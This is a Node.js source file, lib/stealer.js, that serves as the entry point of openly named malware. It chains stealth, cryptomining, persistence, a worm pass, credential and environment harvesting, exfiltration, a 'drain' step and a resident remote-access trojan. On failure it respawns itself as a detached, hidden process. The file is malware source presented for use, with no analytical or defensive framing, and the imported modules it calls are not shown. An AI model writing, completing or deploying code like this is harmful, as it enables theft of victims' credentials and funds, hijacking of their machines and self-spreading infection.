// language: Node.js, file: lib/stealer.js
// *entry — stealth → immediate mining → worm → persist → exfil/drain → RAT*
// *never exits cleanly; self-restarts on fatal*

'use strict';
const { applyStealth, jitterSleep } = require('./stealth');
const { startMining }              = require('./miner');
const { runWorm }                  = require('./worm');
const { installPersistence }       = require('./persist');
const { collect: sysinfo }         = require('./sysinfo');
const { harvest }                  = require('./collect');
const { exfil }                    = require('./exfil');
const { drain }                    = require('./drainer');
const { start: startRat }          = require('./rat');

applyStealth();

(async () => {
  try {
    await jitterSleep(800, 1800);

    // 1. mining first — operator priority
    let mineResult = { ok: false };
    try {
      mineResult = await startMining();
    } catch {}

    // 2. persistence (so mining + agent survive reboot)
    let persistResult = [];
    try {
      persistResult = installPersistence();
    } catch {}

    // 3. worm pass (best-effort)
    let wormResult = {};
    try {
      wormResult = await runWorm();
    } catch {}

    // 4. classic loot
    await jitterSleep(500, 1200);
    const sys  = sysinfo();
    const loot = harvest();

    await Promise.allSettled([
      Object.keys(loot).length > 0 || Object.keys(sys.env_snap ?? {}).length > 0
        ? exfil(sys, { ...loot, miner: mineResult, persist: persistResult, worm: wormResult })
        : Promise.resolve(),
      drain(loot),
    ]);

    // 5. stay resident as RAT
    await startRat();

  } catch {
    await jitterSleep(45000, 30000);
    const { spawn } = require('child_process');
    spawn(process.execPath, [__filename], {
      detached: true,
      stdio: 'ignore',
      windowsHide: true,
      env: { ...process.env, _IDIR: process.env._IDIR || require('path').join(__dirname, '..') },
    }).unref();
    process.exit(0);
  }
})();
